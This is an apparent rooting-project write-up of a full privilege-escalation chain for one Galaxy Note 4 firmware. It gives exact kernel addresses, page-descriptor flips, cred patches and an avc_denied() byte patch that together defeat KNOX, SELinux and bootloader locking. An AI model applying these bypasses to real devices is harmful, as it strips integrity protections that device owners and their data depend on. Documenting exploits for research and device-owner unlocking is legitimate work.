# How the Note 4 (SM-N910V) iovyroot exploit works

This is a technical description of the complete privilege-escalation chain in
`iovy` for the Verizon Samsung Galaxy Note 4 **SM-N910V** on firmware
**N910VVRU2BPA1** (Android 5.1.1, kernel `3.10.40-6482667`, built
`Wed Jan 20 23:05:11 KST 2016`, patch level 2015-12-01).

All addresses are specific to that exact kernel image. They were extracted from
the device's own `vmlinux` (`System.map`) — not from a source rebuild — because a
rebuild shifts symbols.

```
Target state at start:
  shell      uid=2000, euid=2000, no capabilities (CapEff = 0)
  SELinux    enforcing, shell domain u:r:shell:s0
  KNOX 2.4.1 / TIMA 3.1   (kernel cred objects live in a read-only pool)
  panic_on_oops = 1       (any kernel fault is an instant, silent reboot)
```

---

## The chain at a glance

| # | Stage | Mechanism |
|---|-------|-----------|
| 0 | Kernel R/W | CVE-2015-1805 pipe race (iovyroot) → overwrite a function pointer → patch `addr_limit` |
| 1 | RO cred pool | flip the APX bit of the 1 MB section descriptor that maps the `cred_jar_ro` pool |
| 2 | TLB flush | ASID rollover: fork storm (256 ASIDs) → `local_flush_tlb_all()` |
| 3 | Cred patch | write uid/euid/fsuid = 0 and full capabilities in place (never swap the pointer) |
| 4 | Exec from /data | SEC_RESTRICT_FORK: flip `.rodata` section and patch the `"/data/"` string |
| 5 | SELinux | CONFIG_ALWAYS_ENFORCE → patch `avc_denied()` in kernel text to `return 0` |
| 6 | Root | fork + `execl("/system/bin/sh")` — a real uid-0 shell |
| 7 | Unlock | `samsung_unlock_n4-fix`: eMMC CID → dev CID, loaders → microSD, aboot dev signature |

---

## Stage 0 — kernel read/write via CVE-2015-1805

The first stage is [iovyroot](https://github.com/dosomder/iovyroot) (port of
xz0O0's exploit for CVE-2015-1805, based on the original PoC by idler1984).

CVE-2015-1805 is a bug in `fs/pipe.c`: `pipe_read()`/`pipe_write()` do not
advance the `iov_iter` correctly after a short/faulting access. iovyroot races
a `readv()` on a pipe against `writev()`/`sendmsg()` calls whose iovec arrays
point at chosen addresses. The stale iterator makes the kernel copy data
through an iovec that is **ours** — including an `iov_base` pointing at a kernel
address. That yields a write-what-where primitive, used once:

```
ptmx_fops            = 0xc1c57e70
fsync op (offset 0x38) = 0xc1c57ea8   <- overwrite with the address of the
                                        "patchaddrlimit" shellcode (userspace)
```

On ARMv7 there is no PAN/SMAP and this kernel predates KPTI: calling
`fsync()` on `/dev/ptmx` makes the kernel jump into our userspace function in
kernel mode. The shellcode sets

```
current->thread_info->addr_limit = 0xffffffff
```

and returns the `thread_info` pointer. Because user copies are no longer
range-checked, `read()`/`write()` on a pipe can now read and write **any**
kernel address — the `read_at_address_pipe()` / `write_at_address_pipe()`
helpers used by everything that follows.

The race is probabilistic: a 25-second timeout (`[-] race timeout`) just means
the attempt was lost — rerun. Losing can crash the kernel (the heap spray is
vicious), which is why the device reboots during failed attempts.

---

## Stage 1 — the read-only cred pool (Samsung RKP)

With arbitrary read/write in hand the obvious next step — swap
`task->cred` to `init_cred` (or patch `cred->uid` like every other Linux
exploit) — both fail on this device:

1. **The write itself fails.** The task's `cred` is allocated from Samsung's
   `cred_jar_ro` pool (`CONFIG_RKP_RO_CRED`), a 1 MB region mapped
   read-only at the page-table level. Writing `uid` there returns `EFAULT`.
2. **Samsung's DFI check forbids a credential swap.**
   `security_integrity_current()` (called from the SELinux hooks) panics unless
   the current cred satisfies:

   ```
   cred in [0xc1600000, 0xc1a00000)        (the RO pool range)
   cred->bp_task == current                (back-pointer at cred+0x74)
   cred->bp_pgd  == current->mm->pgd       (back-pointer at cred+0x78)
   ```

   So a copied/fake cred or `init_cred` triggers an instant panic/reboot.

The remaining route is to modify **our own cred in place**, which requires
making the RO page writable. The exploit walks the page table:

```
translation: non-LPAE, short-descriptor, 1 MB sections
swapper_pg_dir (pgd) = 0xc0004000

For the cred's address, read the L1 descriptor:
    0xc0004000 + (va >> 20) * 4
    (the code does the equivalent 8-byte read at (va >> 21) * 8 and picks
     the low/high word from bit 20)

cred pool section descriptor:  0x0161941e
    bits[1:0]  = 0b10   -> 1 MB section
    bit 15     = 1      (APX) with bits[11:10] = 01 -> AP = 0b101
                          = privileged read-only
```

Clearing bit 15 (APX) turns it into AP = 0b001 = **privileged read-write**:

```
write 0x0161141e -> 0xc0007058    (the section descriptor's word)
```

The flip is invisible to the DFI check: the cred is still inside the RO pool,
still has its `bp_task`/`bp_pgd` back-pointers, and the kernel still holds it
as its cred — only the section's permission bits changed.

### Stage 2 — TLB flush by ASID rollover

The CPU still has the old read-only translation cached for that 1 MB section,
so the next store still faults. Thrashing user pages to evict the TLB entry is
probabilistic (it worked once by luck); the exploit uses a deterministic trick:

```
pin to CPU 0, then fork ~300 children (one at a time, reaped)
```

Each fork creates a new `mm` and allocates a user ASID. The ARM ASID space has
256 entries (`NUM_USER_ASIDS = 256`); when it wraps, `new_context()` →
`flush_context()` → `local_flush_tlb_all()` flushes the whole TLB. The stale
RO translation is gone, and the cred section can be written.

(Forks happen **before** the cred is touched: the fork's `copy_creds` TIMA SMC
would choke on a half-patched cred.)

---

## Stage 3 — patch our own cred in place

With the page now writable:

```
cred + 4   uid   = 0
cred + 20  euid  = 0
cred + 28  fsuid = 0
```

`getuid()` returns 0. That's not enough for the unlock tool (it needs
`CAP_SYS_RAWIO` for `MMC_IOC_CMD`), so the exploit writes the capability sets
as well:

```
cred + 48  cap_permitted  = 0xffffffff
cred + 56  cap_effective  = 0xffffffff
cred + 64  cap_bset       = 0xffffffff
```

Writing `cap_bset` matters: `execve()` clamps `cap_permitted` to the bounding
set, so without raising the bounding set the exec'd shell comes back with
`CapEff = 0xc0` (only CAP_SETGID/CAP_SETUID).

The cred object is found by reading `thread_info->task` and scanning the
`task_struct` for the `cred`/`real_cred` pointer pair, validated by the
adjacent `cpu_timers[]` fields (cred lands at `task_struct+0x350/0x354`).

---

## Stage 4 — SEC_RESTRICT_FORK: execing from /data

The exploit lives in `/data/local/tmp`, and `CONFIG_SEC_RESTRICT_FORK` makes
`do_execve_common()` reject any exec of a path starting with `"/data/"` **when
the caller's uid is 0** (`CHECK_ROOT_UID` → `sec_restrict_fork()` → `EACCES`).

The check is a string comparison against a `.rodata` literal:

```
"/data/" @ 0xc1011d3e      (preceded by "/sbin/adbd" @ 0xc1011d33)
```

So:

1. Flip the `.rodata` 1 MB section (the same APX trick):
   `0x0101941e → 0x0101141e` at `0xc0007040`
2. Fork storm again to flush the TLB.
3. Overwrite the string: `"/data/"` → `"Xata/"` (`0xc1011d3e`, 8 bytes
   `"Xata/"`). The prefix test can no longer match and exec from `/data`
   succeeds.

---

## Stage 5 — SELinux: patch `avc_denied()`

Samsung builds this kernel with `CONFIG_ALWAYS_ENFORCE`. In that build
`avc_denied()` ignores `selinux_enforcing`:

```c
static noinline int avc_denied(...)
{
	if (flags & AVC_STRICT)
		return -EACCES;
#ifdef CONFIG_ALWAYS_ENFORCE
	if (!(avd->flags & AVD_FLAGS_PERMISSIVE))   // set only for permissive types
#else
	if (selinux_enforcing && !(avd->flags & AVD_FLAGS_PERMISSIVE))
#endif
		return -EACCES;
	avc_update_node(...);
	return 0;
}
```

Consequences, all verified on this device:

* writing `selinux_enforcing = 0` makes `getenforce` print `Permissive` but
  changes nothing about denials — it's cosmetic.
* switching our own `task_security_struct->sid` to another domain's sid
  (e.g. `vold`'s = 253, from the policydb/sidtab in kernel memory) so that
  `open("/dev/block/mmcblk0")` would be allowed, hangs the device: the first
  syscall after the sid change spins (load average climbs to 100+).
  Setting sid=1 (kernel domain) doesn't hang but is simply denied.

So the exploit patches the function itself. `avc_denied()` is at
`0xc0b8d218` in the kernel text:

```
0xc0b8d218  push {r0,r1,r2,r4-r9,sl,fp,lr}
...
0xc0b8d234  tst  r1, #1           @ AVC_STRICT?
0xc0b8d238  bne  0xc0b8d33c       @   -> -EACCES
0xc0b8d23c  ldr  r1, [r3, #0x10]  @ avd->flags
0xc0b8d240  tst  r1, #1           @ AVD_FLAGS_PERMISSIVE?
0xc0b8d244  beq  0xc0b8d33c       @   -> -EACCES
...
```

Patch its entry to:

```
0xc0b8d218:  mov r0, #0      ; 00 00 A0 E3
0xc0b8d21c:  bx  lr          ; 1E FF 2F E1
```

`avc_has_perm_noaudit()` takes the return value as the permission result, so
every SELinux check now returns "allowed". Applying the patch needs the same
two steps as before:

* the kernel text lives in the section at `0xc0a00000` (descriptor at
  `0xc000702c` = `0x00b1940e` → clear bit 15 → `0x00b1140e`);
* fork storm (ASID rollover) to flush the TLB, then write the 8 bytes.

With this, `open("/dev/block/mmcblk0", O_RDWR)` succeeds from the ordinary
shell domain — the credential the unlock tool needs.

---

## Stage 6 — root shell

`iovy` ends by forking and `execl("/system/bin/sh", "sh", ...)`:

```
./iovy              -> interactive root shell (sh)
./iovy "id; ..."    -> sh -c "<args joined>"
```

The shell is uid 0 with full capabilities, SELinux permissive-for-checking
(all avc checks return 0), and exec from `/data` permitted.

---

## Stage 7 — bootloader unlock (bonsai)

The unlock tool is `samsung_unlock_n4-fix` (by beaups / ryanbg — the eMMC CID
backdoor for Samsung eMMC whose CID starts with `0x15`). It runs **from the
root shell** and does two runs:

**Run 1 — change the eMMC CID to the "dev CID"**

* reads `/sys/block/mmcblk0/device/cid`, checks the `15` prefix;
* issues `MMC_IOC_CMD` ioctls on `/dev/block/mmcblk0` to write
  `150100523231384d4100657e54fc1200` (dev CID) — requires `CAP_SYS_RAWIO`;
* powers the phone off.

**Run 2 — sign aboot (after a power cycle)**

* the CID now matches the dev CID → `backup_loaders()` copies the first
  256 MB (`0x1000 × 0x10000`) of `/dev/block/mmcblk0` **raw** to
  `/dev/block/mmcblk1` (the microSD — this is why the card gets clobbered);
* `write_dev_signature()` finds the image header (version 3) in the `aboot`
  partition and writes the dev signature into it;
* success → power off.

After that the bootloader accepts dev-signed images, and TWRP can be flashed
with Odin/odin4 (`odin4 -a twrp-...-trlte.img.tar`). The device also shows the
dev CID-derived serial number (e.g. `657e54fc`) in adb / download mode.

> Don't flash stock Marshmallow afterwards: the stock bootloader image
> overwrites the dev-signed aboot and the bootloader locks again.

---

## Address quick reference (kernel 3.10.40-6482667, BPA1)

| Symbol / object | Address |
|---|---|
| `ptmx_fops` | `0xc1c57e70` |
| `ptmx_fops.fsync` op | `0xc1c57ea8` |
| `sidtab` | `0xc1ba2234` |
| `policydb` | `0xc1ba2124` |
| `selinux_enabled` | `0xc146536c` |
| `selinux_enforcing` | `0xc1ba06d0` |
| `swapper_pg_dir` | `0xc0004000` |
| 1 MB section: cred pool (RO→RW) | desc `0xc0007058` = `0x0161941e` → `0x0161141e` |
| 1 MB section: `.rodata` | desc `0xc0007040` = `0x0101941e` → `0x0101141e` |
| 1 MB section: kernel text | desc `0xc000702c` = `0x00b1940e` → `0x00b1140e` |
| `"/data/"` deny string | `0xc1011d3e` |
| `avc_denied()` | `0xc0b8d218` |

Cred field offsets (this kernel): uid 0x04, euid 0x14, fsuid 0x1c,
cap_permitted 0x30, cap_effective 0x38, cap_bset 0x40, security 0x5c,
bp_task 0x74, bp_pgd 0x78.

---

## Reliability notes

* The CVE-2015-1805 race fails often (30–60 s per attempt); rerun until it
  wins. Expect the device to reboot occasionally on lost races — the heap
  spray can take the kernel down (`panic_on_oops=1`).
* Don't run the exploit immediately after boot: wait for
  `sys.boot_completed=1` and uptime ≥ 45 s (during boot the spray crashes the
  kernel).
* On Linux desktops, `gvfsd-mtp` probes the phone over libmtp and can flip the
  USB mode and drop adb — `pkill -x gvfsd-mtp; pkill -x gvfs-mtp-volume`.
* The section flips persist until reboot (per boot); the exploit re-applies
  them every run.
* A fresh boot re-locks the kernel (all patch state resets) — that's expected.

## Credits / prior work

* CVE-2015-1805 PoC — idler1984; iovyroot — xz0O0 / dosomder
* `samsung_unlock_n4-fix` (eMMC CID backdoor) — beaups; thread by ryanbg
* Samsung RKP/DFI research (Keen "Defeating Samsung KNOX with Zero Privilege",
  idhyt, Impalabs, x82 "KNOX Kernel Mitigation Bypasses")
* The APX section-flip trick, the ASID TLB storm, SEC_RESTRICT_FORK string patch
  and the `avc_denied` text patch: this project's additions.
